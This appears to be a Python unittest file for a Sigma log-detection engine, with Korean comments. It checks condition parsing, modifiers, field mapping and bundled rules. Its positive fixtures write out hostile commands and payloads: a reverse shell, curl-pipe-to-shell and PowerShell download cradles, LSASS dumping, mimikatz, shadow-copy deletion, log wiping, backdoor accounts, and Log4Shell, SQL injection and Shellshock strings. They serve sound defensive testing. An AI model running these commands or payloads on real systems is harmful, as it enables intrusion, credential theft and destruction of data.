"""Sigma 엔진 테스트.  python -m unittest tests/test_sigma.py"""
import base64
import json
import os
import shutil
import sys
import tempfile
import time
import unittest

import yaml

ROOT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..")
sys.path.insert(0, ROOT)

from sels import sigma  # noqa: E402
from sels.models import Event  # noqa: E402
from sels.parsers import WebParser, parse_firewall, parse_syslog, parse_winevent  # noqa: E402
from sels.sigma import (SigmaEngine, SigmaError, SigmaRule, SigmaUnsupported,  # noqa: E402
                            compile_condition, compile_item, event_fields, event_logsource, parse_condition)

RULES_DIR = os.path.join(ROOT, "rules", "sigma")
# 손으로 쓴 기본 규칙 82개 (rules/sigma/sels 의 자동 생성 규칙은 test_sigma_catalog 가 따로 검증)
BUNDLED_DIRS = [os.path.join(RULES_DIR, d) for d in ("windows", "linux", "web", "network")]
WEB_LINE = '203.0.113.10 - - [02/Dec/2026:10:00:00 +0900] "{m} {p} HTTP/1.1" {s} 123 "-" "{ua}"'
SUDO_LINE = "Dec  2 10:00:00 web01 sudo[1]: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND={cmd}"


def ctx(raw="raw text", **flat):
    return sigma._Ctx(Event(source="test", host="h", message="msg", raw=raw), flat)


def web(path, status=200, ua="Mozilla/5.0", method="GET"):
    return WebParser()(WEB_LINE.format(m=method, p=path, s=status, ua=ua))


def sudo(cmd):
    return parse_syslog(SUDO_LINE.format(cmd=cmd))


def winev(eid, channel="Security", provider="Microsoft-Windows-Security-Auditing", **data):
    return parse_winevent({"Channel": channel, "Id": eid, "Provider": provider, "Data": data, "Msg": "x",
                           "Host": "PC01"})


def proc(image, cmdline, parent="C:\\Windows\\explorer.exe"):
    """보안 4688 프로세스 생성 이벤트."""
    return winev(4688, NewProcessName=image, CommandLine=cmdline, ParentProcessName=parent,
                 SubjectUserName="kim", SubjectDomainName="CORP")


def sysmon1(image, cmdline, parent="C:\\Windows\\explorer.exe"):
    return winev(1, channel="Microsoft-Windows-Sysmon/Operational", provider="Microsoft-Windows-Sysmon",
                 Image=image, CommandLine=cmdline, ParentImage=parent)


def ps4104(text):
    return winev(4104, channel="Microsoft-Windows-PowerShell/Operational",
                 provider="Microsoft-Windows-PowerShell", ScriptBlockText=text)


def write_rule(dirpath, name, text):
    p = os.path.join(dirpath, name)
    with open(p, "w", encoding="utf-8") as fh:
        fh.write(text)
    return p


S32 = "C:\\Windows\\System32\\"
PSEXE = S32 + "WindowsPowerShell\\v1.0\\powershell.exe"

# 번들 규칙 파일별 양성 이벤트 (모든 번들 규칙이 최소 하나의 실제 이벤트로 검증된다)
POSITIVE = {
    # Windows 프로세스 생성
    "proc_powershell_encoded_command.yml": lambda: proc(PSEXE, "powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBi"),
    "proc_powershell_download_cradle.yml": lambda: proc(
        PSEXE, "powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a.ps1')\""),
    "proc_powershell_hidden_bypass.yml": lambda: proc(PSEXE, "powershell.exe -nop -w hidden -ep bypass -file a.ps1"),
    "proc_certutil_download_decode.yml": lambda: proc(
        S32 + "certutil.exe", "certutil.exe -urlcache -split -f http://198.51.100.9/a.exe C:\\Temp\\a.exe"),
    "proc_mshta_remote_script.yml": lambda: proc(S32 + "mshta.exe", "mshta.exe http://198.51.100.9/run.hta"),
    "proc_regsvr32_scriptlet.yml": lambda: proc(
        S32 + "regsvr32.exe", "regsvr32 /s /n /u /i:http://198.51.100.9/a.sct scrobj.dll"),
    "proc_rundll32_script_exec.yml": lambda: proc(
        S32 + "rundll32.exe", 'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";alert(1)'),
    "proc_lsass_dump_comsvcs.yml": lambda: proc(
        S32 + "rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\l.dmp full"),
    "proc_lsass_dump_procdump.yml": lambda: proc("C:\\Tools\\procdump64.exe", "procdump64.exe -accepteula -ma lsass.exe o.dmp"),
    "proc_mimikatz_cli.yml": lambda: proc("C:\\Temp\\m.exe", 'm.exe "privilege::debug" "sekurlsa::logonpasswords" exit'),
    "proc_reg_save_sam.yml": lambda: proc(S32 + "reg.exe", "reg save HKLM\\SAM C:\\Temp\\sam.save"),
    "proc_ntdsutil_ifm.yml": lambda: proc(S32 + "ntdsutil.exe", 'ntdsutil "ac i ntds" "ifm" "create full c:\\t" q q'),
    "proc_vssadmin_delete_shadows.yml": lambda: proc(S32 + "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet"),
    "proc_wmic_shadowcopy_delete.yml": lambda: proc(S32 + "wbem\\WMIC.exe", "wmic shadowcopy delete"),
    "proc_bcdedit_recovery_off.yml": lambda: proc(S32 + "bcdedit.exe", "bcdedit /set {default} recoveryenabled No"),
    "proc_wbadmin_delete_backup.yml": lambda: proc(S32 + "wbadmin.exe", "wbadmin delete catalog -quiet"),
    "proc_net_user_add.yml": lambda: proc(S32 + "net.exe", "net user hacker P@ssw0rd1 /add"),
    "proc_net_localgroup_admin_add.yml": lambda: proc(S32 + "net.exe", "net localgroup administrators hacker /add"),
    "proc_schtasks_suspicious_create.yml": lambda: proc(
        S32 + "schtasks.exe", 'schtasks /create /sc minute /tn upd /tr "C:\\Users\\Public\\a.exe"'),
    "proc_at_job.yml": lambda: proc(S32 + "at.exe", "at 13:00 /every:M c:\\temp\\a.bat"),
    "proc_wmic_process_create.yml": lambda: proc(S32 + "wbem\\WMIC.exe", "wmic /node:10.0.0.2 process call create cmd.exe"),
    "proc_office_spawn_shell.yml": lambda: proc(
        S32 + "cmd.exe", "cmd.exe /c echo x", parent="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"),
    "proc_webserver_spawn_shell.yml": lambda: proc(
        S32 + "whoami.exe", "whoami", parent="C:\\Windows\\System32\\inetsrv\\w3wp.exe"),
    "proc_script_host_user_dir.yml": lambda: proc(S32 + "wscript.exe", "wscript.exe C:\\Users\\kim\\Downloads\\invoice.js"),
    "proc_defender_tampering.yml": lambda: proc(PSEXE, "powershell Set-MpPreference -DisableRealtimeMonitoring $true"),
    "proc_enable_rdp_registry.yml": lambda: proc(
        S32 + "reg.exe", 'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections '
                         '/t REG_DWORD /d 0 /f'),
    "proc_netsh_firewall_disable.yml": lambda: proc(S32 + "netsh.exe", "netsh advfirewall set allprofiles state off"),
    "proc_netsh_portproxy.yml": lambda: proc(
        S32 + "netsh.exe", "netsh interface portproxy add v4tov4 listenport=8443 connectaddress=10.0.0.5 connectport=3389"),
    "proc_reg_run_key_persistence.yml": lambda: proc(
        S32 + "reg.exe", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v upd /d C:\\a.exe"),
    "proc_clear_eventlog_cli.yml": lambda: proc(S32 + "wevtutil.exe", "wevtutil cl Security"),
    "proc_bitsadmin_transfer.yml": lambda: proc(
        S32 + "bitsadmin.exe", "bitsadmin /transfer job http://198.51.100.9/a.exe C:\\a.exe"),
    "proc_whoami_privileges.yml": lambda: proc(S32 + "whoami.exe", "whoami /priv"),
    "proc_powershell_new_localuser.yml": lambda: proc(PSEXE, "powershell New-LocalUser -Name x -Password $p"),
    # PowerShell 4104
    "ps_script_mimikatz_amsi_bypass.yml": lambda: ps4104("Invoke-Mimikatz -DumpCreds"),
    "ps_script_download_execute.yml": lambda: ps4104("IEX (New-Object Net.WebClient).DownloadString('http://x/a')"),
    "ps_script_reflective_load.yml": lambda: ps4104(
        "[System.Reflection.Assembly]::Load([Convert]::FromBase64String($b))"),
    # 보안/시스템 이벤트
    "sec_audit_log_cleared.yml": lambda: winev(1102),
    "sys_eventlog_cleared.yml": lambda: winev(104, channel="System", provider="Microsoft-Windows-Eventlog"),
    "sys_service_suspicious_path.yml": lambda: winev(7045, channel="System", provider="Service Control Manager",
                                                     ServiceName="upd", ImagePath="C:\\Users\\Public\\svc.exe"),
    "sys_service_remote_exec_tool.yml": lambda: winev(7045, channel="System", provider="Service Control Manager",
                                                      ServiceName="PSEXESVC", ImagePath="%SystemRoot%\\PSEXESVC.exe"),
    "sec_user_account_created.yml": lambda: winev(4720, TargetUserName="backdoor"),
    "sec_admin_group_member_added.yml": lambda: winev(4732, TargetUserName="Administrators", MemberName="CN=evil"),
    "sec_scheduled_task_suspicious.yml": lambda: winev(
        4698, TaskName="\\upd", TaskContent="<Exec><Command>powershell.exe</Command><Arguments>-w hidden</Arguments>"),
    "sec_audit_policy_changed.yml": lambda: winev(4719),
    # Linux
    "lnx_reverse_shell.yml": lambda: sudo("/bin/bash -c bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"),
    "lnx_download_pipe_shell.yml": lambda: sudo("/bin/sh -c curl -fsSL http://198.51.100.9/i.sh | sh"),
    "lnx_base64_decode_exec.yml": lambda: sudo("/bin/bash -c echo ZWNobyBoaQ== | base64 -d | bash"),
    "lnx_crontab_modification.yml": lambda: sudo("/usr/bin/crontab -e"),
    "lnx_ssh_authorized_keys.yml": lambda: sudo("/bin/sh -c echo ssh-rsa AAAAB3Nz >> /root/.ssh/authorized_keys"),
    "lnx_history_clearing.yml": lambda: sudo("/bin/bash -c history -c"),
    "lnx_log_wiping.yml": lambda: sudo("/bin/rm -rf /var/log/auth.log"),
    "lnx_setuid_bit.yml": lambda: sudo("/bin/chmod u+s /tmp/bash"),
    "lnx_kernel_module_load.yml": lambda: sudo("/sbin/insmod /tmp/rk.ko"),
    "lnx_useradd_command.yml": lambda: sudo("/usr/sbin/useradd -m backdoor"),
    "lnx_privileged_group_add.yml": lambda: sudo("/usr/sbin/usermod -aG sudo backdoor"),
    "lnx_shadow_read.yml": lambda: sudo("/bin/cat /etc/shadow"),
    "lnx_disable_security_controls.yml": lambda: sudo("/usr/sbin/ufw disable"),
    "lnx_cryptominer.yml": lambda: sudo("/tmp/xmrig -o stratum+tcp://pool.example:3333"),
    "lnx_tmp_exec_prep.yml": lambda: sudo("/bin/chmod +x /tmp/payload"),
    "lnx_sudo_not_in_sudoers.yml": lambda: parse_syslog(
        "Dec  2 10:00:00 web01 sudo[1]:      bob : user NOT in sudoers ; TTY=pts/0 ; PWD=/home/bob ; "
        "USER=root ; COMMAND=/bin/ls"),
    "lnx_sshd_protocol_probe.yml": lambda: parse_syslog(
        "Dec  2 10:00:00 web01 sshd[5]: Did not receive identification string from 198.51.100.1 port 5555"),
    "lnx_su_auth_failure.yml": lambda: parse_syslog(
        "Dec  2 10:00:00 web01 su[7]: pam_unix(su:auth): authentication failure; logname=bob uid=1000 euid=0 "
        "tty=pts/0 ruser=bob rhost=  user=root"),
    "lnx_root_password_changed.yml": lambda: parse_syslog(
        "Dec  2 10:00:00 web01 passwd[9]: pam_unix(passwd:chauthtok): password changed for root"),
    # 웹
    "web_webshell_known_names.yml": lambda: web("/c99.php?act=ls"),
    "web_upload_dir_script_exec.yml": lambda: web("/wp-content/uploads/2026/12/x.php"),
    "web_scanner_user_agent.yml": lambda: web("/", ua="sqlmap/1.8#stable (https://sqlmap.org)"),
    "web_sql_injection.yml": lambda: web("/item?id=1%27%20UNION%20SELECT%20user,pass%20FROM%20users--"),
    "web_xss_attempt.yml": lambda: web("/s?q=%3Cscript%3Ealert(1)%3C/script%3E"),
    "web_path_traversal_lfi.yml": lambda: web("/view?f=../../../../etc/passwd"),
    "web_command_injection.yml": lambda: web("/ping?host=127.0.0.1;cat%20/etc/passwd"),
    "web_log4shell.yml": lambda: web("/", ua="${jndi:ldap://198.51.100.9/a}"),
    "web_spring4shell.yml": lambda: web("/app?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x"),
    "web_struts_ognl.yml": lambda: web(
        "/s.action?x=%25%7B(%23_memberAccess%3D%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS)%7D"),
    "web_php_code_injection.yml": lambda: web(
        "/index.php?s=/Index/think/app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id"),
    "web_shellshock.yml": lambda: web("/cgi-bin/status", ua="() { :; }; /bin/bash -c id"),
    "web_ssrf_cloud_metadata.yml": lambda: web("/fetch?url=http://169.254.169.254/latest/meta-data/"),
    "web_admin_panel_probe.yml": lambda: web("/phpmyadmin/index.php", 404),
    "web_sensitive_file_probe.yml": lambda: web("/.env", 404),
    "web_sensitive_file_served.yml": lambda: web("/.git/config", 200),
    "web_exchange_proxyshell.yml": lambda: web(
        "/autodiscover/autodiscover.json?@evil.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@evil.com"),
    "web_xmlrpc_wordpress.yml": lambda: web("/xmlrpc.php", method="POST"),
    # 방화벽
    "fw_db_port_probe.yml": lambda: parse_firewall(
        "Dec  2 10:00:00 fw kernel: [UFW BLOCK] IN=eth0 OUT= SRC=192.0.2.77 DST=10.0.0.5 PROTO=TCP SPT=1 DPT=3306"),
}

NEGATIVE = [
    lambda: web("/"), lambda: web("/products?id=12"), lambda: web("/blog/how-to-select-a-laptop"),
    lambda: web("/search?q=union+station"), lambda: web("/static/app.js?v=3"), lambda: web("/login", method="POST"),
    lambda: web("/images/logo.png"), lambda: web("/board/view.php?no=1234&page=2"),
    lambda: proc(S32 + "notepad.exe", "notepad.exe C:\\Users\\kim\\memo.txt"),
    lambda: proc(PSEXE, "powershell.exe -NoProfile -File C:\\scripts\\backup.ps1"),
    lambda: proc(S32 + "net.exe", "net use Z: \\\\fileserver\\share"),
    lambda: proc(S32 + "reg.exe", "reg query HKLM\\Software\\Microsoft"),
    lambda: proc(S32 + "schtasks.exe", "schtasks /query /fo LIST"),
    lambda: proc(S32 + "cmd.exe", "cmd.exe /c dir", parent="C:\\Windows\\explorer.exe"),
    lambda: sysmon1("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe --type=renderer"),
    lambda: winev(4624, IpAddress="10.0.0.3", TargetUserName="kim", LogonType="2"),
    lambda: winev(7045, channel="System", provider="Service Control Manager", ServiceName="Spooler2",
                  ImagePath="C:\\Program Files\\Vendor\\svc.exe"),
    lambda: winev(4732, TargetUserName="Users", MemberName="CN=kim"),
    lambda: sudo("/usr/bin/apt update"), lambda: sudo("/bin/systemctl restart nginx"),
    lambda: sudo("/usr/bin/crontab -l"), lambda: sudo("/bin/chmod 644 /etc/nginx/nginx.conf"),
    lambda: sudo("/usr/bin/tail -f /var/log/nginx/access.log"),
    lambda: parse_syslog("Dec  2 10:00:09 web01 sshd[11]: Accepted publickey for deploy from 10.0.0.2 port 2 ssh2"),
    lambda: parse_firewall(
        "Dec  2 10:00:00 fw kernel: [UFW BLOCK] IN=eth0 OUT= SRC=192.0.2.77 DST=10.0.0.5 PROTO=TCP SPT=1 DPT=8080"),
]


class TestConditionParser(unittest.TestCase):
    T, F = staticmethod(lambda c: True), staticmethod(lambda c: False)

    def ev(self, cond, **vals):
        sels = {k: (self.T if v else self.F) for k, v in vals.items()}
        return compile_condition(cond, sels)(None)

    def test_precedence(self):
        # and 가 or 보다 우선
        self.assertTrue(self.ev("a or b and c", a=1, b=0, c=0))
        self.assertFalse(self.ev("(a or b) and c", a=1, b=0, c=0))
        self.assertTrue(self.ev("a and b or c", a=0, b=0, c=1))
        self.assertEqual(parse_condition("a or b and c"), ("or", [("id", "a"), ("and", [("id", "b"), ("id", "c")])]))

    def test_not(self):
        self.assertFalse(self.ev("a and not b", a=1, b=1))
        self.assertTrue(self.ev("a and not b", a=1, b=0))
        self.assertTrue(self.ev("not a and b", a=0, b=1))   # not 은 바로 뒤에만 적용
        self.assertFalse(self.ev("not (a or b)", a=0, b=1))
        self.assertTrue(self.ev("not not a", a=1))
        self.assertTrue(self.ev("a AND NOT b", a=1, b=0))   # 대소문자 무시

    def test_quantifiers(self):
        self.assertTrue(self.ev("1 of sel*", sel1=0, sel2=1, other=0))
        self.assertFalse(self.ev("all of sel*", sel1=0, sel2=1, other=1))
        self.assertTrue(self.ev("all of sel*", sel1=1, sel2=1, other=0))
        self.assertTrue(self.ev("1 of them", a=0, b=1))
        self.assertFalse(self.ev("all of them", a=0, b=1))
        self.assertTrue(self.ev("all of them", a=1, b=1, _hidden=0))  # '_' 로 시작하면 them 에서 제외
        self.assertTrue(self.ev("any of sel_*", sel_a=1))
        self.assertTrue(self.ev("2 of s*", s1=1, s2=0, s3=1))
        self.assertFalse(self.ev("2 of s*", s1=1, s2=0, s3=0))
        self.assertTrue(self.ev("1 of sel* and not 1 of filter*", sel1=1, filter1=0, filter2=0))
        self.assertFalse(self.ev("1 of sel* and not 1 of filter*", sel1=1, filter1=0, filter2=1))

    def test_list_condition_is_or(self):
        sels = {"a": self.F, "b": self.T}
        self.assertTrue(compile_condition(["a", "b"], sels)(None))

    def test_errors(self):
        for bad in ["a and", "(a or b", "a b", "a or or b", ")", "", "1 of", "1 of nomatch*", "undefined_sel",
                    "a and ()"]:
            with self.assertRaises(SigmaError, msg=bad):
                compile_condition(bad, {"a": self.T, "b": self.T})

    def test_aggregation_rejected(self):
        with self.assertRaises(SigmaUnsupported):
            parse_condition("selection | count() by src_ip > 10")

    def test_no_eval(self):
        with self.assertRaises(SigmaError):
            compile_condition("__import__('os').system('x')", {"a": self.T})


class TestModifiers(unittest.TestCase):
    def m(self, field, mods, values, **flat):
        return compile_item(field, mods, values)(ctx(**flat))

    def test_equals_case_insensitive_and_wildcards(self):
        self.assertTrue(self.m("Image", [], "C:\\WINDOWS\\cmd.exe", Image="c:\\windows\\CMD.EXE"))
        self.assertFalse(self.m("Image", [], "cmd.exe", Image="c:\\windows\\cmd.exe"))
        self.assertTrue(self.m("Image", [], "*\\cmd.exe", Image="c:\\windows\\cmd.exe"))
        # Sigma 에서 '\*' 는 문자 그대로의 *, '\\*' 는 역슬래시 + 와일드카드
        self.assertTrue(self.m("Image", [], "c:\\\\*\\cm?.exe", Image="c:\\windows\\cmd.exe"))
        self.assertFalse(self.m("Image", [], "c:\\\\*\\cm?.exe", Image="c:\\windows\\cmdd.exe"))
        self.assertFalse(self.m("Image", [], "c:\\*\\cm?.exe", Image="c:\\windows\\cmd.exe"))
        self.assertTrue(self.m("x", [], "a\\*b", x="a*b"))     # 이스케이프된 * 는 문자 그대로
        self.assertFalse(self.m("x", [], "a\\*b", x="aXb"))
        self.assertTrue(self.m("x", [], ["no", "yes"], x="YES"))  # 값 목록 = OR
        self.assertTrue(self.m("EventID", [], 4688, EventID=4688))
        self.assertFalse(self.m("missing", [], "a", x="a"))
        self.assertTrue(self.m("CommandLine", [], "*", CommandLine="anything"))

    def test_contains_startswith_endswith(self):
        self.assertTrue(self.m("c", ["contains"], "MiniDump", c="rundll32 comsvcs.dll, minidump 1"))
        self.assertTrue(self.m("c", ["startswith"], "rundll32", c="RUNDLL32 x"))
        self.assertFalse(self.m("c", ["startswith"], "x", c="rundll32 x"))
        self.assertTrue(self.m("c", ["endswith"], ".EXE", c="a.exe"))
        self.assertTrue(self.m("c", ["contains"], "a*c", c="xxabbbcxx"))  # 와일드카드 + contains

    def test_all(self):
        self.assertTrue(self.m("c", ["contains", "all"], ["ab", "cd"], c="..ab..cd.."))
        self.assertFalse(self.m("c", ["contains", "all"], ["ab", "cd"], c="..ab.."))
        self.assertFalse(self.m("c", ["contains"], ["zz", "cd"], c="..ab.."))

    def test_cased(self):
        self.assertFalse(self.m("c", ["contains", "cased"], "ABC", c="xabcx"))
        self.assertTrue(self.m("c", ["contains", "cased"], "ABC", c="xABCx"))

    def test_re(self):
        self.assertTrue(self.m("c", ["re"], r"^a\d+b$", c="a123b"))
        self.assertFalse(self.m("c", ["re"], r"abc", c="ABC"))          # 기본은 대소문자 구분
        self.assertTrue(self.m("c", ["re"], r"(?i)abc", c="ABC"))
        self.assertTrue(self.m("c", ["re", "i"], r"abc", c="xABCx"))
        self.assertTrue(self.m("c", ["re", "m"], r"^b$", c="a\nb\nc"))
        self.assertTrue(self.m("c", ["re", "s"], r"a.b", c="a\nb"))
        self.assertTrue(self.m("c", ["re", "all"], [r"a", r"b"], c="ab"))
        self.assertFalse(self.m("c", ["re", "all"], [r"a", r"z"], c="ab"))
        with self.assertRaises(SigmaUnsupported):
            compile_item("c", ["re"], "(unclosed")

    def test_cidr(self):
        self.assertTrue(self.m("ip", ["cidr"], ["10.0.0.0/8", "192.168.0.0/16"], ip="10.2.3.4"))
        self.assertFalse(self.m("ip", ["cidr"], "10.0.0.0/8", ip="11.2.3.4"))
        self.assertTrue(self.m("ip", ["cidr"], "2001:db8::/32", ip="2001:db8::1"))
        self.assertFalse(self.m("ip", ["cidr"], "10.0.0.0/8", ip="not-an-ip"))

    def test_base64(self):
        enc = base64.b64encode(b"http://evil").decode()
        self.assertTrue(self.m("c", ["base64", "contains"], "http://evil", c=f"powershell -e {enc}"))
        self.assertFalse(self.m("c", ["base64", "contains"], "http://evil", c=f"powershell -e {enc.lower()}"))
        self.assertTrue(self.m("c", ["base64"], "abc", c=base64.b64encode(b"abc").decode()))

    def test_base64offset(self):
        for prefix in (b"", b"x", b"xy", b"xyz", b"long prefix ."):
            blob = base64.b64encode(prefix + b"Invoke-Mimikatz" + b" tail").decode()
            self.assertTrue(self.m("c", ["base64offset", "contains"], "Invoke-Mimikatz", c=blob), prefix)
        blob = base64.b64encode(b"nothing interesting here").decode()
        self.assertFalse(self.m("c", ["base64offset", "contains"], "Invoke-Mimikatz", c=blob))
        wide = base64.b64encode("xIEX ".encode("utf-16-le")).decode()
        self.assertTrue(self.m("c", ["wide", "base64offset", "contains"], "IEX", c=wide))

    def test_windash(self):
        for cl in ["certutil -urlcache -f", "certutil /urlcache /f", "certutil \u2013urlcache", "certutil \u2014urlcache"]:
            self.assertTrue(self.m("c", ["windash", "contains"], " -urlcache", c=cl), cl)
        self.assertFalse(self.m("c", ["windash", "contains"], " -urlcache", c="certutil urlcache"))

    def test_numeric(self):
        self.assertTrue(self.m("n", ["gt"], 10, n="11"))
        self.assertFalse(self.m("n", ["gt"], 10, n=10))
        self.assertTrue(self.m("n", ["gte"], 10, n=10))
        self.assertTrue(self.m("n", ["lt"], 10, n="9.5"))
        self.assertTrue(self.m("n", ["lte"], 10, n=10))
        self.assertFalse(self.m("n", ["lt"], 10, n="abc"))
        self.assertFalse(self.m("n", ["lt"], 10))
        with self.assertRaises(SigmaError):
            compile_item("n", ["gt"], "abc")

    def test_exists_and_null(self):
        self.assertTrue(self.m("a", ["exists"], True, a="1"))
        self.assertFalse(self.m("a", ["exists"], True, b="1"))
        self.assertTrue(self.m("a", ["exists"], False, b="1"))
        self.assertTrue(self.m("a", [], None, b="1"))         # null = 필드 없음
        self.assertTrue(self.m("a", [], None, a=""))          # 또는 빈 값
        self.assertFalse(self.m("a", [], None, a="x"))
        self.assertTrue(self.m("a", [], [None, "x"], a="x"))  # null 과 값 OR
        self.assertTrue(self.m("a", [], "", a=""))

    def test_fieldref(self):
        self.assertTrue(self.m("a", ["fieldref"], "b", a="Same", b="same"))
        self.assertFalse(self.m("a", ["fieldref"], "b", a="x", b="y"))
        self.assertTrue(self.m("a", ["fieldref", "endswith"], "b", a="c:\\x\\evil.exe", b="evil.exe"))

    def test_keywords(self):
        c = ctx(raw="Dec 2 host sshd: Did not receive identification string")
        self.assertTrue(compile_item(None, [], ["identification STRING"])(c))
        self.assertFalse(compile_item(None, [], ["nothing"])(c))
        self.assertTrue(compile_item(None, ["all"], ["sshd", "receive"])(c))
        self.assertFalse(compile_item(None, ["all"], ["sshd", "nope"])(c))

    def test_unsupported(self):
        with self.assertRaises(SigmaUnsupported):
            compile_item("a", ["expand"], "%x%")
        with self.assertRaises(SigmaUnsupported):
            compile_item("a", ["bogus"], "x")
        with self.assertRaises(SigmaError):
            compile_item("a", ["contains", "startswith"], "x")


class TestFieldMapping(unittest.TestCase):
    def test_web(self):
        ev = web("/a/b.php?x=%27%20or%201%3D1", 404, ua="curl/8")
        f = event_fields(ev)
        self.assertEqual(event_logsource(ev), ((), (), ("webserver",)))
        self.assertEqual(f["cs-method"], "GET")
        self.assertEqual(f["cs-uri-stem"], "/a/b.php")
        self.assertEqual(f["cs-uri-query"], "x=' or 1=1")
        self.assertEqual(f["c-uri"], "/a/b.php?x=' or 1=1")
        self.assertEqual((f["sc-status"], f["c-useragent"], f["c-ip"]), (404, "curl/8", "203.0.113.10"))

    def test_linux_sudo(self):
        ev = sudo("/usr/bin/curl -s http://x | sh")
        prods, svcs, cats = event_logsource(ev)
        self.assertEqual(prods, ("linux",))
        self.assertIn("sudo", svcs)
        self.assertIn("auth", svcs)
        self.assertEqual(cats, ("process_creation",))
        f = event_fields(ev)
        self.assertEqual((f["CommandLine"], f["Image"], f["user"], f["program"]),
                         ("/usr/bin/curl -s http://x | sh", "/usr/bin/curl", "deploy", "sudo"))
        self.assertTrue(f["message"].startswith("deploy : TTY"))

    def test_linux_sshd(self):
        ev = parse_syslog("Dec  2 10:00:01 web01 sshd[11]: Failed password for root from 198.51.100.23 port 1 ssh2")
        self.assertEqual(event_logsource(ev), (("linux",), ("auth", "syslog", "sshd"), ()))
        f = event_fields(ev)
        self.assertEqual((f["src_ip"], f["user"], f["action"]), ("198.51.100.23", "root", "ssh_fail"))

    def test_windows_4688(self):
        ev = proc(S32 + "cmd.exe", "cmd /c whoami", parent="C:\\x\\w3wp.exe")
        self.assertEqual(event_logsource(ev), (("windows",), ("security",), ("process_creation",)))
        f = event_fields(ev)
        self.assertEqual((f["Image"], f["ParentImage"], f["EventID"], f["Channel"]),
                         (S32 + "cmd.exe", "C:\\x\\w3wp.exe", 4688, "Security"))
        self.assertEqual(f["Provider_Name"], "Microsoft-Windows-Security-Auditing")
        self.assertEqual(f["User"], "CORP\\kim")

    def test_windows_sysmon_and_ps(self):
        self.assertEqual(event_logsource(sysmon1("a.exe", "a"))[1:], (("sysmon",), ("process_creation",)))
        self.assertEqual(event_logsource(ps4104("x"))[1:], (("powershell",), ("ps_script",)))
        ev = winev(7045, channel="System", ServiceName="s", ImagePath="p")
        self.assertEqual(event_logsource(ev), (("windows",), ("system",), ()))
        self.assertEqual(event_fields(ev)["ServiceName"], "s")

    def test_firewall(self):
        ev = parse_firewall("2026-12-02 10:00:00 DROP TCP 192.0.2.8 10.0.0.5 51000 3389 52 S 0 0 0 - - - RECEIVE")
        f = event_fields(ev)
        self.assertEqual(event_logsource(ev), ((), (), ("firewall",)))
        self.assertEqual((f["src_ip"], f["dst_ip"], f["dst_port"], f["action"]),
                         ("192.0.2.8", "10.0.0.5", "3389", "BLOCK"))


class TestBundledRules(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.eng = SigmaEngine(BUNDLED_DIRS, min_level="informational")
        cls.stats = cls.eng.load()
        cls.by_file = {os.path.basename(r.file): r for r in cls.eng.rules}

    def fired(self, ev):
        self.assertIsNotNone(ev)
        files = {r.rule_id: os.path.basename(r.file) for r in self.eng.rules}
        return {files[a.rule_id] for a in self.eng.process(ev)}

    def test_load_no_errors(self):
        self.assertEqual(self.stats["errors"], [])
        self.assertEqual(self.stats["skipped_unsupported"], 0)
        self.assertGreaterEqual(self.stats["loaded"], 60)
        for sub in ("windows", "linux", "web"):
            self.assertTrue(any(f"{os.sep}{sub}{os.sep}" in r.file for r in self.eng.rules), sub)

    def test_rule_metadata(self):
        ids = set()
        for r in self.eng.rules:
            self.assertEqual(r.author, "SelS", r.file)
            self.assertTrue(r.mitre, f"MITRE 태그 없음: {r.file}")
            self.assertTrue(r.tactics, f"전술 태그 없음: {r.file}")
            self.assertRegex(r.id, r"^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$")
            ids.add(r.id)
        self.assertEqual(len(ids), len(self.eng.rules))

    def test_every_bundled_rule_has_positive_case(self):
        self.assertEqual(set(self.by_file) - set(POSITIVE), set(), "양성 테스트가 없는 규칙")

    def test_positive(self):
        for fname, mk in POSITIVE.items():
            with self.subTest(rule=fname):
                self.assertIn(fname, self.by_file)
                self.assertIn(fname, self.fired(mk()))

    def test_negative(self):
        for i, mk in enumerate(NEGATIVE):
            with self.subTest(i=i):
                self.assertEqual(self.fired(mk()), set())

    def test_sysmon_process_creation(self):
        ev = sysmon1(S32 + "vssadmin.exe", "vssadmin delete shadows /all /quiet")
        self.assertIn("proc_vssadmin_delete_shadows.yml", self.fired(ev))

    def test_windash_slash_variant(self):
        ev = proc(S32 + "certutil.exe", "certutil.exe /urlcache /split /f http://x/a.exe")
        self.assertIn("proc_certutil_download_decode.yml", self.fired(ev))

    def test_filter_not(self):
        # WMI 제공자 자신이 만든 process call create 는 제외
        ev = proc(S32 + "wbem\\WmiPrvSE.exe", "wmiprvse process call create x")
        self.assertNotIn("proc_wmic_process_create.yml", self.fired(ev))

    def test_logsource_isolation(self):
        # 웹 로그의 문자열은 Windows 규칙을 건드리지 않는다
        out = self.fired(web("/x?c=vssadmin%20delete%20shadows"))
        self.assertFalse(any(f.startswith(("proc_", "lnx_")) for f in out))

    def test_alert_shape(self):
        alerts = self.eng.process(POSITIVE["proc_lsass_dump_comsvcs.yml"]())
        a = [x for x in alerts if x.rule_id == self.by_file["proc_lsass_dump_comsvcs.yml"].rule_id][0]
        self.assertTrue(a.title.startswith("[Sigma] "))
        self.assertEqual(a.severity, 4)
        self.assertEqual(a.category, "credential-access")
        self.assertEqual(a.mitre, "T1003.001")
        self.assertFalse(a.block)
        self.assertEqual(len(a.samples), 1)
        self.assertIn("selection_dll", a.description)
        self.assertIn("CommandLine=", a.description)
        self.assertEqual(a.host, "PC01")

    def test_never_blocks(self):
        for mk in POSITIVE.values():
            for a in self.eng.process(mk()):
                self.assertFalse(a.block, a.rule_id)
                self.assertTrue(a.rule_id.startswith("sigma."))

